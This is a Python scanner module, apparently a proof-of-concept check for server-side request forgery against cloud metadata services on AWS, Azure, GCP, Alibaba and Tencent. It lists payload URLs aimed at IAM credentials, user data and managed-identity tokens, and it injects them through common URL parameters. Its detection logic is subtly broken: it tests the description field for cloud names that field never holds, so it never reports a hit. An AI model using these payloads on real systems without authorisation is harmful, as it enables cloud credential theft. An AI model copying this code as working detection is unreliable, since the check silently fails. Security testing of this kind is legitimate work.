"""云平台元数据 SSRF 检测 POC（AWS/Azure/GCP/阿里云/腾讯云）"""

from modules.poc.base import BasePOC
from utils.logger import ScanResult
from core.config import SEVERITY_HIGH


class CloudMetadataSSRFPOC(BasePOC):
    tags = ["aws", "ssrf"]
    name = "云平台元数据服务 SSRF 漏洞"
    severity = SEVERITY_HIGH
    category = "SSRF 漏洞"

    # 各云平台元数据服务地址
    METADATA_TARGETS = [
        # AWS
        ("http://169.254.169.254/latest/meta-data/", "AWS", "基础元数据"),
        ("http://169.254.169.254/latest/meta-data/instance-id", "AWS", "实例 ID"),
        ("http://169.254.169.254/latest/meta-data/iam/security-credentials/", "AWS", "IAM 凭证"),
        ("http://169.254.169.254/latest/meta-data/hostname", "AWS", "主机名"),
        ("http://169.254.169.254/latest/user-data/", "AWS", "用户数据（可能含密码）"),
        # Azure
        ("http://169.254.169.254/metadata/instance?api-version=2021-02-01", "Azure", "实例信息"),
        ("http://169.254.169.254/metadata/identity/oauth2/token", "Azure", "Managed Identity Token"),
        # GCP
        ("http://metadata.google.internal/computeMetadata/v1/instance/", "GCP", "实例信息"),
        ("http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/", "GCP", "服务账号"),
        # 阿里云
        ("http://100.100.100.200/latest/meta-data/", "阿里云", "基础元数据"),
        ("http://100.100.100.200/latest/meta-data/instance-id", "阿里云", "实例 ID"),
        # 腾讯云
        ("http://metadata.tencentyun.com/latest/meta-data/", "腾讯云", "基础元数据"),
    ]

    # 常见 SSRF 注入参数
    SSRF_PARAMS = [
        "url", "redirect", "next", "target", "link",
        "file", "path", "dest", "html", "uri",
        "continue", "return", "go", "site", "r",
        "proxy", "api", "src", "source",
    ]

    async def check(self):
        """
        云平台元数据 SSRF 检测

        危害：
        1. AWS：获取 IAM 临时凭证 → 接管 S3/EC2 等资源
        2. Azure：获取 Managed Identity Token → 访问 Azure 资源
        3. GCP：获取实例凭证 → 访问 GCP API
        4. 阿里云：获取实例元数据 → 可能包含密码/Token

        修复：
        1. 禁止用户参数指向内网/元数据地址
        2. 使用白名单限制可访问的 URL
        3. 云服务器配置 IMDSv2（AWS）或 Metadata v2（Azure）
        """
        target = self.target.url.rstrip("/")
        found = []

        for param in self.get_params(self.SSRF_PARAMS)[:10]:  # 限制参数数量
            for url, cloud, desc in self.METADATA_TARGETS[:5]:  # 每参数测前5个
                import urllib.parse
                test_url = f"{target}?{param}={urllib.parse.quote(url)}"
                resp = await self.http.get(test_url)
                if not resp:
                    continue

                text = resp.get("text", "")
                status = resp.get("status", 0)

                # 成功访问元数据服务的特征
                evidence_detail = ""
                is_hit = False

                if "AWS" in desc or "阿里云" in desc or "腾讯云" in desc:
                    # AWS/阿里云/腾讯云 返回 XML 或明文
                    if "instance-id" in text or "instanceId" in text:
                        is_hit = True
                        evidence_detail = "返回包含 instance-id"
                    elif "ami-id" in text or "instance-type" in text:
                        is_hit = True
                        evidence_detail = "返回包含 AMI 信息"

                elif "Azure" in desc:
                    # Azure 返回 JSON
                    if '"compute"' in text or '"network"' in text:
                        is_hit = True
                        evidence_detail = "返回包含 Azure 实例信息"

                elif "GCP" in desc:
                    # GCP 需要 Header: Metadata-Flavor: Google
                    if "instance" in text.lower() or "project" in text.lower():
                        is_hit = True
                        evidence_detail = "返回包含 GCP 实例信息"

                if is_hit:
                    found.append((param, cloud, desc, evidence_detail))
                    self.logger.add_result(ScanResult(
                        module="漏洞扫描",
                        name=f"云平台元数据 SSRF（{cloud}）",
                        severity=self.severity,
                        target=test_url,
                        detail=f"参数 {param} 存在 SSRF 漏洞，可访问 {cloud} 元数据服务",
                        evidence=f"Payload: {url}\n"
                               f"云平台: {cloud}\n"
                               f"描述: {desc}\n"
                               f"证据: {evidence_detail}\n"
                               f"响应片段: {text[:200]}",
                        solution="1. 使用白名单限制用户可访问的 URL\n"
                                "2. AWS: 启用 IMDSv2（要求 PUT 令牌）\n"
                                "3. Azure: 使用 Managed Identity 并限制访问\n"
                                "4. GCP: 配置 OS Login 和防火墙规则\n"
                                "5. 禁止应用角色访问元数据服务（最小权限原则）"
                    ))
                    return True  # 找到一个即返回

        if not found:
            return None